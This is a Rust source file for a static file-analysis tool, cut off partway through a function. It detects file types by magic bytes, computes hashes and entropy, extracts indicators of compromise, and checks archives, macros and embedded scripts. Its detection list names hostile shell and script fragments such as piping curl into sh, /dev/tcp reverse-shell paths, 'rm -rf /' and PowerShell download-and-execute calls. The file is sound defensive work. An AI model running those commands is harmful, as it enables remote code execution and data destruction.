use crate::types::*;
use md5::Md5;
use once_cell::sync::Lazy;
use rayon::prelude::*;
use regex::bytes::{Regex as BytesRegex, RegexSet as BytesRegexSet};
use sha1::Sha1;
use sha2::{Digest, Sha256};
use std::collections::HashSet;
use std::io::Read;

// ─── Scan budgets for huge binaries (keeps 167MB+ analysis under ~1-2s) ──────
const MAX_IOC_HEAD_BYTES: usize = 8 * 1024 * 1024;  // First 8 MB
const MAX_IOC_TAIL_BYTES: usize = 4 * 1024 * 1024;  // Last 4 MB
const MAX_STRINGS_HEAD_BYTES: usize = 8 * 1024 * 1024;
const MAX_STRINGS_COUNT: usize = 4000;
const MAX_IOC_PER_KIND: usize = 150;

// ─── Byte-level Regex patterns compiled once (zero UTF-8 copy) ───────────────

static RE_IPV4: Lazy<BytesRegex> = Lazy::new(|| {
    BytesRegex::new(r"\b(?:(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\b")
        .unwrap()
});

static RE_URL: Lazy<BytesRegex> = Lazy::new(|| {
    BytesRegex::new(r#"https?://[A-Za-z0-9\-._~:/?#\[\]@!$&'()*+,;=%]{4,200}"#).unwrap()
});

static RE_DOMAIN: Lazy<BytesRegex> = Lazy::new(|| {
    BytesRegex::new(r"\b(?:[a-zA-Z0-9](?:[a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+(?:com|net|org|io|ru|cn|de|uk|fr|jp|kr|br|info|biz|xyz|top|site|online|club|shop|app|dev|gov|edu|mil|co)\b").unwrap()
});

static RE_BASE64: Lazy<BytesRegex> = Lazy::new(|| {
    BytesRegex::new(r"(?:[A-Za-z0-9+/]{4}){16,}(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?").unwrap()
});

static RE_SO_LIB: Lazy<BytesRegex> = Lazy::new(|| {
    BytesRegex::new(r"lib[a-zA-Z0-9_\-]+\.so(?:\.\d+)*").unwrap()
});

static RE_DLL_NAME: Lazy<BytesRegex> = Lazy::new(|| {
    BytesRegex::new(r"[A-Za-z][a-zA-Z0-9_\-]{1,60}\.(?:dll|DLL)").unwrap()
});

static RE_DANGEROUS_SET: Lazy<BytesRegexSet> = Lazy::new(|| {
    let escaped: Vec<String> = DANGEROUS_PATTERNS
        .iter()
        .map(|(pat, _)| regex::escape(pat))
        .collect();
    BytesRegexSet::new(escaped).unwrap()
});

fn scan_slices(data: &[u8], head_max: usize, tail_max: usize) -> Vec<(usize, &[u8])> {
    if data.len() <= head_max + tail_max {
        vec![(0, data)]
    } else {
        let tail_start = data.len() - tail_max;
        vec![(0, &data[..head_max]), (tail_start, &data[tail_start..])]
    }
}

static DANGEROUS_PATTERNS: Lazy<Vec<(&'static str, Severity)>> = Lazy::new(|| {
    vec![
        // Shell/Script
        ("curl | sh", Severity::Critical),
        ("curl|sh", Severity::Critical),
        ("wget | sh", Severity::Critical),
        ("wget|sh", Severity::Critical),
        ("bash -i", Severity::Critical),
        ("bash -c", Severity::High),
        ("/dev/tcp/", Severity::Critical),
        ("/dev/udp/", Severity::Critical),
        ("base64 -d", Severity::High),
        ("base64 --decode", Severity::High),
        ("eval $(", Severity::Critical),
        ("eval `", Severity::Critical),
        ("$(curl", Severity::Critical),
        ("$(wget", Severity::Critical),
        ("chmod +x", Severity::Medium),
        ("chmod 777", Severity::High),
        ("rm -rf /", Severity::Critical),
        ("dd if=", Severity::Medium),
        // Python
        ("eval(", Severity::High),
        ("exec(", Severity::High),
        ("__import__", Severity::High),
        ("os.system(", Severity::High),
        ("subprocess.Popen(", Severity::Medium),
        ("subprocess.call(", Severity::Medium),
        // PowerShell
        ("Invoke-Expression", Severity::Critical),
        ("IEX(", Severity::Critical),
        ("IEX (", Severity::Critical),
        ("DownloadString(", Severity::High),
        ("DownloadFile(", Severity::High),
        ("Net.WebClient", Severity::Medium),
        ("Hidden", Severity::Medium),
        ("bypass", Severity::Medium),
        // JS
        ("document.write(", Severity::Medium),
        ("unescape(", Severity::High),
        ("fromCharCode(", Severity::High),
        // Windows API (PE) — process injection APIs remain High/Critical; standard OS APIs are Info
        ("VirtualAlloc", Severity::Low),
        ("VirtualProtect", Severity::Medium),
        ("WriteProcessMemory", Severity::Critical),
        ("CreateRemoteThread", Severity::Critical),
        ("ptrace", Severity::Medium),
        ("mmap", Severity::Info),
        ("LoadLibrary", Severity::Info),
        ("GetProcAddress", Severity::Info),
        ("ShellExecute", Severity::Info),
        ("WinExec", Severity::Medium),
        ("CreateProcess", Severity::Info),
        // Network
        ("connect(", Severity::Info),
        ("socket(", Severity::Info),
        ("bind(", Severity::Info),
        ("WSAStartup", Severity::Info),
        // PHP
        ("system(", Severity::High),
        ("passthru(", Severity::High),
        ("shell_exec(", Severity::High),
        ("popen(", Severity::High),
        ("proc_open(", Severity::High),
    ]
});

// ─── Magic bytes detection ────────────────────────────────────────────────────

pub fn detect_file_kind(data: &[u8], extension: &str) -> MagicResult {
    let magic_bytes_hex = data
        .iter()
        .take(16)
        .map(|b| format!("{:02X}", b))
        .collect::<Vec<_>>()
        .join(" ");

    let detected_kind = detect_kind_from_bytes(data);
    let declared_kind = extension_to_kind(extension);

    let mismatch = !kinds_compatible(&detected_kind, &declared_kind)
        && declared_kind != FileKind::Unknown
        && detected_kind != FileKind::Unknown;

    let mismatch_detail = if mismatch {
        Some(format!(
            "Extension declares {:?} but magic bytes indicate {:?}",
            declared_kind, detected_kind
        ))
    } else {
        None
    };

    MagicResult {
        detected_kind,
        declared_extension: extension.to_string(),
        mismatch,
        mismatch_detail,
        magic_bytes_hex,
    }
}

fn detect_kind_from_bytes(data: &[u8]) -> FileKind {
    if data.len() < 4 {
        return FileKind::Unknown;
    }

    // ELF & AppImage (Type 2 AppImage starts with \x7fELF and has 'A','I',0x02 at offset 8)
    if data.starts_with(b"\x7fELF") {
        if data.len() > 10 && &data[8..11] == b"AI\x02" {
            return FileKind::AppImage;
        }
        if data.len() > 17 && data[16] == 3 {
            return FileKind::SharedLib;
        }
        return FileKind::Elf;
    }

    // Mach-O (32/64-bit, little/big endian)
    if matches!(
        &data[0..4],
        [0xFE, 0xED, 0xFA, 0xCE]
            | [0xFE, 0xED, 0xFA, 0xCF]
            | [0xCE, 0xFA, 0xED, 0xFE]
            | [0xCF, 0xFA, 0xED, 0xFE]
    ) {
        return FileKind::MachO;
    }

    // Java Class vs Mach-O Fat Binary (0xCAFEBABE)
    if data.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]) {
        // Java class has major version >= 45 at bytes 6..8
        if data.len() >= 8 {
            let major = u16::from_be_bytes([data[6], data[7]]);
            if major >= 45 {
                return FileKind::JavaClass;
            }
        }
        return FileKind::MachO;
    }

    // WebAssembly (\0asm)
    if data.starts_with(b"\x00asm") {
        return FileKind::Wasm;
    }

    // Debian archive (.deb uses Unix `ar` format: "!<arch>\n")
    if data.starts_with(b"!<arch>\n") && data[..data.len().min(512)].windows(13).any(|w| w == b"debian-binary") {
        return FileKind::Deb;
    }

    // PE (Windows)
    if data.starts_with(b"MZ") {
        return FileKind::Pe;
    }

    // Windows Shortcut (.lnk)
    if data.len() >= 20 && data.starts_with(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00]) {
        return FileKind::Lnk;
    }

    // PDF
    if data.starts_with(b"%PDF") {
        return FileKind::Pdf;
    }

    // ZIP family (docx/xlsx/pptx/odt/apk/jar/zip)
    if data.starts_with(b"PK\x03\x04") || data.starts_with(b"PK\x05\x06") {
        return detect_zip_subtype(data);
    }

    // RAR
    if data.starts_with(b"Rar!") {
        return FileKind::Rar;
    }

    // 7z
    if data.starts_with(b"7z\xbc\xaf\x27\x1c") {
        return FileKind::SevenZip;
    }

    // GZip / tar.gz
    if data.starts_with(b"\x1f\x8b") {
        return FileKind::TarGz;
    }

    // XZ
    if data.len() >= 6 && data.starts_with(&[0xFD, 0x37, 0x7A, 0x58, 0x5A, 0x00]) {
        return FileKind::Xz;
    }

    // BZip2
    if data.starts_with(b"BZh") {
        return FileKind::Bz2;
    }

    // Zstandard
    if data.starts_with(&[0x28, 0xB5, 0x2F, 0xFD]) {
        return FileKind::Zstd;
    }

    // SQLite database
    if data.len() >= 16 && data.starts_with(b"SQLite format 3\0") {
        return FileKind::Sqlite;
    }

    // ISO 9660 ("CD001" at offset 0x8001)
    if data.len() > 0x8006 && &data[0x8001..0x8006] == b"CD001" {
        return FileKind::Iso;
    }

    // JPEG
    if data.starts_with(b"\xff\xd8\xff") {
        return FileKind::Jpeg;
    }

    // PNG
    if data.starts_with(b"\x89PNG\r\n\x1a\n") {
        return FileKind::Png;
    }

    // GIF
    if data.starts_with(b"GIF87a") || data.starts_with(b"GIF89a") {
        return FileKind::Gif;
    }

    // WebP / AVI / WAV
    if data.len() >= 12 && &data[0..4] == b"RIFF" {
        if &data[8..12] == b"WEBP" {
            return FileKind::Webp;
        }
        if &data[8..12] == b"WAVE" || &data[8..12] == b"AVI " {
            return FileKind::AudioVideo;
        }
    }

    // MP4 / MOV / MKV / MP3 / OGG / FLAC
    if (data.len() >= 12 && &data[4..8] == b"ftyp")
        || data.starts_with(&[0x1A, 0x45, 0xDF, 0xA3])
        || data.starts_with(b"ID3")
        || data.starts_with(b"OggS")
        || data.starts_with(b"fLaC")
    {
        return FileKind::AudioVideo;
    }

    // BMP
    if data.starts_with(b"BM") && data.len() >= 14 {
        return FileKind::Bmp;
    }

    // ICO
    if data.starts_with(&[0x00, 0x00, 0x01, 0x00]) {
        return FileKind::Ico;
    }

    // OLE2 (old Office: .doc, .xls, .ppt, .msi)
    if data.starts_with(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1") {
        return FileKind::MsOfficeOld;
    }

    // RTF
    if data.starts_with(b"{\\rtf") {
        return FileKind::Rtf;
    }

    // RPM
    if data.starts_with(b"\xed\xab\xee\xdb") {
        return FileKind::Rpm;
    }

    // Text-based formats & scripts (inspect first 2KB safely)
    let head_len = data.len().min(2048);
    if let Ok(text) = std::str::from_utf8(&data[..head_len]) {
        let trimmed = text.trim_start_matches('\u{feff}').trim_start();
        let lower = trimmed.to_lowercase();
        let first_line = trimmed.lines().next().unwrap_or("").trim();

        if first_line.starts_with("#!") {
            if first_line.contains("bash") || first_line.contains("/sh") || first_line.contains("zsh") {
                return FileKind::ShellScript;
            }
            if first_line.contains("python") {
                return FileKind::Python;
            }
            if first_line.contains("perl") {
                return FileKind::Perl;
            }
            if first_line.contains("ruby") {
                return FileKind::Ruby;
            }
            if first_line.contains("node") {
                return FileKind::JavaScript;
            }
        }
        if lower.starts_with("<?php") || lower.contains("<?php") {
            return FileKind::Php;
        }
        if lower.contains("<svg") {
            return FileKind::Svg;
        }
        if lower.starts_with("<!doctype html") || lower.starts_with("<html") || lower.contains("<html") {
            return FileKind::Html;
        }
        if lower.starts_with("<?xml") {
            return FileKind::Xml;
        }
        if (trimmed.starts_with('{') || trimmed.starts_with('[')) && trimmed.contains(':') {
            return FileKind::Json;
        }
        if lower.starts_with("@echo off") || lower.starts_with("rem ") {
            return FileKind::BatchFile;
        }
    }

    FileKind::Unknown
}

fn detect_zip_subtype(data: &[u8]) -> FileKind {
    // Properly parse ZIP central directory (std::str::from_utf8 fails on binary ZIP streams!)
    let cursor = std::io::Cursor::new(data);
    if let Ok(mut archive) = zip::ZipArchive::new(cursor) {
        let mut has_manifest = false;
        let mut has_dex = false;
        let mut has_android_manifest = false;
        let mut has_ooxml = false;
        let mut has_odt = false;

        for i in 0..archive.len().min(128) {
            if let Ok(file) = archive.by_index(i) {
                let name = file.name();
                if name.starts_with("word/") || name.starts_with("xl/") || name.starts_with("ppt/") {
                    has_ooxml = true;
                    break;
                }
                if name == "AndroidManifest.xml" {
                    has_android_manifest = true;
                }
                if name == "classes.dex" {
                    has_dex = true;
                }
                if name == "META-INF/MANIFEST.MF" {
                    has_manifest = true;
                }
                if name == "mimetype" || name == "content.xml" {
                    has_odt = true;
                }
            }
        }

        if has_ooxml {
            return FileKind::MsOfficeNew;
        }
        if has_android_manifest || has_dex {
            return FileKind::Apk;
        }
        if has_manifest {
            return FileKind::Jar;
        }
        if has_odt {
            return FileKind::Odt;
        }
    }

    FileKind::Zip
}

fn extension_to_kind(ext: &str) -> FileKind {
    match ext.to_lowercase().trim_start_matches('.') {
        "elf" | "bin" | "out" => FileKind::Elf,
        "exe" | "dll" | "sys" | "ocx" | "scr" => FileKind::Pe,
        "macho" | "dylib" => FileKind::MachO,
        "wasm" => FileKind::Wasm,
        "class" => FileKind::JavaClass,
        "jar" | "war" => FileKind::Jar,
        "apk" => FileKind::Apk,
        "appimage" => FileKind::AppImage,
        "deb" => FileKind::Deb,
        "rpm" => FileKind::Rpm,
        "so" => FileKind::SharedLib,
        "msi" => FileKind::Msi,
        "lnk" => FileKind::Lnk,
        "pdf" => FileKind::Pdf,
        "doc" | "xls" | "ppt" => FileKind::MsOfficeOld,
        "docx" | "xlsx" | "pptx" | "docm" | "xlsm" | "pptm" => FileKind::MsOfficeNew,
        "rtf" => FileKind::Rtf,
        "odt" | "ods" | "odp" => FileKind::Odt,
        "sh" | "bash" | "zsh" => FileKind::ShellScript,
        "py" | "pyw" => FileKind::Python,
        "ps1" | "psm1" => FileKind::PowerShell,
        "js" | "mjs" | "cjs" | "ts" => FileKind::JavaScript,
        "bat" | "cmd" => FileKind::BatchFile,
        "vbs" | "vbe" => FileKind::Vbs,
        "php" => FileKind::Php,
        "pl" | "pm" => FileKind::Perl,
        "rb" => FileKind::Ruby,
        "html" | "htm" => FileKind::Html,
        "svg" => FileKind::Svg,
        "xml" | "xsl" => FileKind::Xml,
        "json" => FileKind::Json,
        "sql" => FileKind::Sql,
        "txt" | "md" | "log" | "csv" | "ini" | "cfg" | "conf" | "yaml" | "yml" | "toml" => FileKind::PlainText,
        "zip" => FileKind::Zip,
        "rar" => FileKind::Rar,
        "7z" => FileKind::SevenZip,
        "gz" | "tgz" | "tar" => FileKind::TarGz,
        "xz" | "txz" => FileKind::Xz,
        "bz2" | "tbz2" => FileKind::Bz2,
        "zst" => FileKind::Zstd,
        "iso" | "img" => FileKind::Iso,
        "db" | "sqlite" | "sqlite3" => FileKind::Sqlite,
        "jpg" | "jpeg" => FileKind::Jpeg,
        "png" => FileKind::Png,
        "gif" => FileKind::Gif,
        "webp" => FileKind::Webp,
        "bmp" => FileKind::Bmp,
        "ico" => FileKind::Ico,
        "mp4" | "mkv" | "avi" | "mov" | "mp3" | "wav" | "ogg" | "flac" | "webm" => FileKind::AudioVideo,
        _ => FileKind::Unknown,
    }
}

fn kinds_compatible(a: &FileKind, b: &FileKind) -> bool {
    if a == b {
        return true;
    }
    matches!(
        (a, b),
        (FileKind::Elf, FileKind::SharedLib)
            | (FileKind::SharedLib, FileKind::Elf)
            | (FileKind::MsOfficeOld, FileKind::Msi)
            | (FileKind::Msi, FileKind::MsOfficeOld)
            | (FileKind::Zip, FileKind::MsOfficeNew)
            | (FileKind::Zip, FileKind::Odt)
            | (FileKind::Zip, FileKind::Jar)
            | (FileKind::Zip, FileKind::Apk)
            | (FileKind::MsOfficeNew, FileKind::Zip)
            | (FileKind::Odt, FileKind::Zip)
            | (FileKind::Jar, FileKind::Zip)
            | (FileKind::Apk, FileKind::Zip)
            | (FileKind::Svg, FileKind::Xml)
            | (FileKind::Xml, FileKind::Svg)
            | (FileKind::PlainText, FileKind::Json)
            | (FileKind::Json, FileKind::PlainText)
            | (FileKind::PlainText, FileKind::Xml)
            | (FileKind::PlainText, FileKind::ShellScript)
            | (FileKind::PlainText, FileKind::Python)
            | (FileKind::PlainText, FileKind::Html)
    )
}

// ─── Hash computation (parallel across cores) ─────────────────────────────────

pub fn compute_hashes(data: &[u8]) -> HashResult {
    let ((md5, sha1), sha256) = rayon::join(
        || {
            rayon::join(
                || hex::encode(Md5::digest(data)),
                || hex::encode(Sha1::digest(data)),
            )
        },
        || hex::encode(Sha256::digest(data)),
    );
    HashResult { md5, sha1, sha256 }
}

// ─── Shannon entropy (single-pass parallel, max 256 blocks) ───────────────────

pub fn compute_entropy(data: &[u8]) -> EntropyResult {
    if data.is_empty() {
        return EntropyResult {
            overall: 0.0,
            blocks: Vec::new(),
            is_packed: false,
            is_encrypted: false,
        };
    }

    // Dynamically scale block size so IPC payload stays <= ~256 blocks even for 1GB+ files
    let block_size = (data.len() / 256).max(4096);

    let chunk_stats: Vec<(u64, [u64; 256], f64)> = data
        .par_chunks(block_size)
        .enumerate()
        .map(|(idx, chunk)| {
            let mut counts = [0u64; 256];
            for &b in chunk {
                counts[b as usize] += 1;
            }
            let ent = entropy_from_counts(&counts, chunk.len() as f64);
            ((idx * block_size) as u64, counts, ent)
        })
        .collect();

    let mut total_counts = [0u64; 256];
    let mut blocks = Vec::with_capacity(chunk_stats.len());

    for (offset, counts, ent) in chunk_stats {
        for i in 0..256 {
            total_counts[i] += counts[i];
        }
        blocks.push(EntropyBlock {
            offset,
            entropy: ent,
        });
    }

    let overall = entropy_from_counts(&total_counts, data.len() as f64);

    EntropyResult {
        overall,
        blocks,
        is_packed: overall > 7.0,
        is_encrypted: overall > 7.5,
    }
}

fn entropy_from_counts(counts: &[u64; 256], len: f64) -> f64 {
    if len == 0.0 {
        return 0.0;
    }
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f64 / len;
            -p * p.log2()
        })
        .sum()
}

fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    entropy_from_counts(&counts, data.len() as f64)
}

fn is_inherently_compressed(kind: &FileKind) -> bool {
    matches!(
        kind,
        FileKind::Deb
            | FileKind::Rpm
            | FileKind::AppImage
            | FileKind::Zip
            | FileKind::Jar
            | FileKind::Apk
            | FileKind::Rar
            | FileKind::SevenZip
            | FileKind::TarGz
            | FileKind::Xz
            | FileKind::Bz2
            | FileKind::Zstd
            | FileKind::Iso
            | FileKind::MsOfficeNew
            | FileKind::Odt
            | FileKind::Jpeg
            | FileKind::Png
            | FileKind::Gif
            | FileKind::Webp
            | FileKind::AudioVideo
            | FileKind::Pdf
    )
}

fn is_script_kind(kind: &FileKind) -> bool {
    matches!(
        kind,
        FileKind::ShellScript
            | FileKind::Python
            | FileKind::PowerShell
            | FileKind::JavaScript
            | FileKind::BatchFile
            | FileKind::Vbs
            | FileKind::Php
            | FileKind::Perl
            | FileKind::Ruby
            | FileKind::Html
            | FileKind::Svg
    )
}

fn is_likely_base64(bytes: &[u8]) -> bool {
    if bytes.len() < 64 {
        return false;
    }
    let mut has_upper = false;
    let mut has_lower = false;
    let mut has_digit = false;
    let mut has_b64_sym = false;
    for &b in bytes {
        if b.is_ascii_uppercase() {
            has_upper = true;
        } else if b.is_ascii_lowercase() {
            has_lower = true;
        } else if b.is_ascii_digit() {
            has_digit = true;
        } else if b == b'+' || b == b'/' || b == b'=' {
            has_b64_sym = true;
        }
    }
    // Reject CamelCase symbol names (no digits/symbols) and repeated tables (AAAABBBB...)
    if !(has_upper && has_lower && (has_digit || has_b64_sym)) {
        return false;
    }
    // Real encoded payloads have high character entropy (>= 4.6 bits/char)
    shannon_entropy(bytes) >= 4.6
}

fn is_version_like_ipv4(ip: &str) -> bool {
    let parts: Vec<&str> = ip.split('.').collect();
    if parts.len() != 4 {
        return true;
    }
    // Common Windows manifest / assembly versions: 1.0.0.0, 6.0.0.0, 10.0.0.0, x.y.0.0, 0.x.y.z
    parts[0] == "0"
        || (parts[2] == "0" && parts[3] == "0")
        || parts[0] == "255"
}

fn classify_url_severity(url: &str, is_script: bool) -> Severity {
    let lower = url.to_lowercase();
    // Benign license / documentation / standard OSS references
    const BENIGN_PATTERNS: &[&str] = &[
        "license",
        "copyright",
        "lgpl",
        "gpl",
        "w3.org",
        "schemas.microsoft.com",
        "schemas.openxmlformats.org",
        "mozilla.org",
        "gnu.org",
        "apache.org",
        "creativecommons.org",
        "openssl.org",
        "musl-libc.org",
        "llvm.org",
        "rust-lang.org",
        "chromium.org",
        "github.com/appimage/",
        "github.com/libfuse/",
        "github.com/vasi/squashfuse",
        "github.com/facebook/zstd",
    ];
    if BENIGN_PATTERNS.iter().any(|p| lower.contains(p)) {
        return Severity::Info;
    }

    // Raw IP in URL or direct payload download extension
    let has_raw_ip = lower
        .split("://")
        .nth(1)
        .and_then(|rest| rest.split('/').next())
        .map(|host| {
            let h = host.split(':').next().unwrap_or("");
            RE_IPV4.is_match(h.as_bytes())
        })
        .unwrap_or(false);

    let has_payload_ext = [".sh", ".ps1", ".exe", ".dll", ".bat", ".vbs", ".scr", ".elf"]
        .iter()
        .any(|ext| lower.ends_with(ext));

    if has_raw_ip || has_payload_ext {
        return if is_script { Severity::High } else { Severity::Medium };
    }

    if is_script && lower.starts_with("http://") {
        return Severity::Medium;
    }

    Severity::Info
}

// ─── IOC extraction (zero-copy byte regex + RegexSet + O(1) dedup) ────────────

pub fn extract_iocs(data: &[u8], kind: &FileKind) -> Vec<IocEntry> {
    // Raw compressed streams (e.g. .deb, .zip, .tar.gz, .png, .jpg) produce random byte
    // collisions against text regexes; skip raw stream IOC regexes for compressed containers.
    if matches!(
        kind,
        FileKind::Deb
            | FileKind::Rpm
            | FileKind::Zip
            | FileKind::Jar
            | FileKind::Apk
            | FileKind::Rar
            | FileKind::SevenZip
            | FileKind::TarGz
            | FileKind::Xz
            | FileKind::Bz2
            | FileKind::Zstd
            | FileKind::Iso
            | FileKind::Jpeg
            | FileKind::Png
            | FileKind::Gif
            | FileKind::Webp
            | FileKind::AudioVideo
    ) {
        return Vec::new();
    }

    let slices = scan_slices(data, MAX_IOC_HEAD_BYTES, MAX_IOC_TAIL_BYTES);
    let mut results: Vec<IocEntry> = Vec::new();
    let mut seen: HashSet<(u8, String)> = HashSet::new();
    let is_script = is_script_kind(kind);

    // IPv4
    let mut ipv4_count = 0usize;
    'ipv4: for &(base, slice) in &slices {
        for m in RE_IPV4.find_iter(slice) {
            let val = String::from_utf8_lossy(m.as_bytes()).into_owned();
            if is_version_like_ipv4(&val) {
                continue;
            }
            if !seen.insert((0, val.clone())) {
                continue;
            }
            let severity = if val.starts_with("127.") {
                Severity::Info
            } else if val.starts_with("192.168.")
                || val.starts_with("10.")
                || val.starts_with("172.")
            {
                Severity::Info
            } else if is_script {
                Severity::Medium
            } else {
                Severity::Low
            };
            results.push(IocEntry {
                kind: IocKind::Ipv4,
                value: val,
                context: None,
                offset: Some((base + m.start()) as u64),
                severity,
            });
            ipv4_count += 1;
            if ipv4_count >= MAX_IOC_PER_KIND {
                break 'ipv4;
            }
        }
    }

    // URLs
    let mut url_count = 0usize;
    'url: for &(base, slice) in &slices {
        for m in RE_URL.find_iter(slice) {
            let val = String::from_utf8_lossy(m.as_bytes()).into_owned();
            if !seen.insert((1, val.clone())) {
                continue;
            }
            let severity = classify_url_severity(&val, is_script);
            results.push(IocEntry {
                kind: IocKind::Url,
                value: val,
                context: None,
                offset: Some((base + m.start()) as u64),
                severity,
            });
            url_count += 1;
            if url_count >= MAX_IOC_PER_KIND {
                break 'url;
            }
        }
    }

    // Domains
    let mut domain_count = 0usize;
    'domain: for &(base, slice) in &slices {
        for m in RE_DOMAIN.find_iter(slice) {
            let val = String::from_utf8_lossy(m.as_bytes()).into_owned();
            if val.ends_with("microsoft.com")
                || val.ends_with("apple.com")
                || val.ends_with("google.com")
                || val.ends_with("gnu.org")
            {
                continue;
            }
            if !seen.insert((2, val.clone())) {
                continue;
            }
            results.push(IocEntry {
                kind: IocKind::Domain,
                value: val,
                context: None,
                offset: Some((base + m.start()) as u64),
                severity: if is_script { Severity::Low } else { Severity::Info },
            });
            domain_count += 1;
            if domain_count >= MAX_IOC_PER_KIND {
                break 'domain;
            }
        }
    }

    // Base64 blobs (filtered against symbol names & repetitive tables)
    let mut b64_count = 0usize;
    'b64: for &(base, slice) in &slices {
        for m in RE_BASE64.find_iter(slice) {
            let bytes = m.as_bytes();
            if is_likely_base64(bytes) {
                let preview = String::from_utf8_lossy(&bytes[..32]);
                let val = format!("{}…[{}b]", preview, bytes.len());
                if !seen.insert((3, val.clone())) {
                    continue;
                }
                let ctx = String::from_utf8_lossy(&bytes[..bytes.len().min(128)]).into_owned();
                results.push(IocEntry {
                    kind: IocKind::Base64Blob,
                    value: val,
                    context: Some(ctx),
                    offset: Some((base + m.start()) as u64),
                    severity: if is_script { Severity::High } else { Severity::Low },
                });
                b64_count += 1;
                if b64_count >= MAX_IOC_PER_KIND {
                    break 'b64;
                }
            }
        }
    }

    // Dangerous API/command patterns — single-pass RegexSet DFA!
    for &(base, slice) in &slices {
        let matches = RE_DANGEROUS_SET.matches(slice);
        for idx in matches.into_iter() {
            let (pattern, severity) = &DANGEROUS_PATTERNS[idx];
            if !seen.insert((4, (*pattern).to_string())) {
                continue;
            }
            let pat_bytes = pattern.as_bytes();
            let pos = slice
                .windows(pat_bytes.len())
                .position(|w| w == pat_bytes)
                .unwrap_or(0);
            let start = pos.saturating_sub(20);
            let end = (pos + pat_bytes.len() + 40).min(slice.len());
            let context = String::from_utf8_lossy(&slice[start..end])
                .replace('\n', " ")
                .replace('\r', "");
            results.push(IocEntry {
                kind: IocKind::DangerousCall,
                value: (*pattern).to_string(),
                context: Some(context),
                offset: Some((base + pos) as u64),
                severity: severity.clone(),
            });
        }
    }

    results
}

// ─── Polyglot / trailing data ─────────────────────────────────────────────────

pub fn check_polyglot(data: &[u8], kind: &FileKind) -> PolyglotResult {
    let (trailing_start, trailing_bytes) = match kind {
        FileKind::Jpeg => find_jpeg_eoi(data),
        FileKind::Png => find_png_iend(data),
        FileKind::Gif => find_gif_trailer(data),
        _ => (data.len(), 0),
    };

    let (trailing_data_detected, trailing_kind) = if trailing_bytes > 64 {
        let trailing = &data[trailing_start..];
        (true, Some(detect_kind_from_bytes(trailing)))
    } else {
        (false, None)
    };

    // Check archive contents
    let (archive_contents, suspicious_archive_entries) = match kind {
        FileKind::Zip
        | FileKind::Jar
        | FileKind::Apk
        | FileKind::MsOfficeNew
        | FileKind::Odt => inspect_zip_contents(data),
        _ => (Vec::new(), Vec::new()),
    };

    PolyglotResult {
        trailing_data_detected,
        trailing_bytes: trailing_bytes as u64,
        trailing_kind,
        archive_contents,
        suspicious_archive_entries,
    }
}

fn find_jpeg_eoi(data: &[u8]) -> (usize, usize) {
    // Find last FFD9 (EOI marker)
    for i in (0..data.len().saturating_sub(1)).rev() {
        if data[i] == 0xFF && data[i + 1] == 0xD9 {
            let eoi_end = i + 2;
            return (eoi_end, data.len() - eoi_end);
        }
    }
    (data.len(), 0)
}

fn find_png_iend(data: &[u8]) -> (usize, usize) {
    // Find IEND chunk
    let iend_marker = b"IEND";
    for i in 0..data.len().saturating_sub(12) {
        if &data[i..i + 4] == iend_marker {
            // IEND chunk is 12 bytes: 4-len + 4-type + 0-data + 4-crc
            let end = i + 12;
            return (end, data.len().saturating_sub(end));
        }
    }
    (data.len(), 0)
}

fn find_gif_trailer(data: &[u8]) -> (usize, usize) {
    // GIF trailer is 0x3B at end
    if data.last() == Some(&0x3B) {
        (data.len(), 0)
    } else if let Some(pos) = data.iter().rposition(|&b| b == 0x3B) {
        (pos + 1, data.len() - pos - 1)
    } else {
        (data.len(), 0)
    }
}

fn inspect_zip_contents(data: &[u8]) -> (Vec<ArchiveEntry>, Vec<String>) {
    let mut entries = Vec::new();
    let mut suspicious = Vec::new();

    let cursor = std::io::Cursor::new(data);
    if let Ok(mut archive) = zip::ZipArchive::new(cursor) {
        for i in 0..archive.len() {
            if let Ok(file) = archive.by_index(i) {
                let name = file.name().to_string();
                let size = file.size();
                let ext = std::path::Path::new(&name)
                    .extension()
                    .and_then(|e| e.to_str())
                    .unwrap_or("")
                    .to_lowercase();

                let is_executable = matches!(
                    ext.as_str(),
                    "elf" | "exe" | "dll" | "so" | "appimage"
                ) || name.ends_with(".elf")
                    || (!name.contains('.') && size > 1024);

                let is_script = matches!(
                    ext.as_str(),
                    "sh" | "py" | "ps1" | "js" | "bat" | "vbs" | "php" | "pl" | "cmd"
                );

                if is_executable || is_script {
                    suspicious.push(name.clone());
                }

                entries.push(ArchiveEntry {
                    path: name,
                    size,
                    is_executable,
                    is_script,
                    extension: ext,
                });
            }
        }
    }

    (entries, suspicious)
}

// ─── Macro / PDF action detection ────────────────────────────────────────────

pub fn check_macros(data: &[u8], kind: &FileKind) -> MacroResult {
    match kind {
        FileKind::Pdf => check_pdf_actions(data),
        FileKind::MsOfficeOld | FileKind::Msi => check_ole_macros(data),
        FileKind::MsOfficeNew => check_ooxml_macros(data),
        FileKind::Rtf => check_rtf_macros(data),
        FileKind::Svg | FileKind::Html => check_web_script_payloads(data),
        FileKind::Lnk => check_lnk_payloads(data),
        _ => MacroResult {
            has_macros: false,
            macro_indicators: Vec::new(),
            has_external_links: false,
            external_links: Vec::new(),
            pdf_actions: Vec::new(),
            has_javascript: false,
            has_launch_action: false,
            has_open_action: false,
        },
    }
}

fn check_web_script_payloads(data: &[u8]) -> MacroResult {
    let text = String::from_utf8_lossy(&data[..data.len().min(2 * 1024 * 1024)]).to_lowercase();
    let mut indicators = Vec::new();
    let mut has_js = false;

    for kw in &["<script", "javascript:", "onload=", "onerror=", "onclick=", "<foreignobject", "eval(", "document.cookie"] {
        if text.contains(kw) {
            indicators.push(kw.to_string());
            if *kw == "<script" || *kw == "javascript:" || *kw == "onload=" || *kw == "onerror=" {
                has_js = true;
            }
        }
    }

    let external_links: Vec<String> = RE_URL
        .find_iter(&data[..data.len().min(2 * 1024 * 1024)])
        .take(50)
        .map(|m| String::from_utf8_lossy(m.as_bytes()).into_owned())
        .collect();

    MacroResult {
        has_macros: has_js,
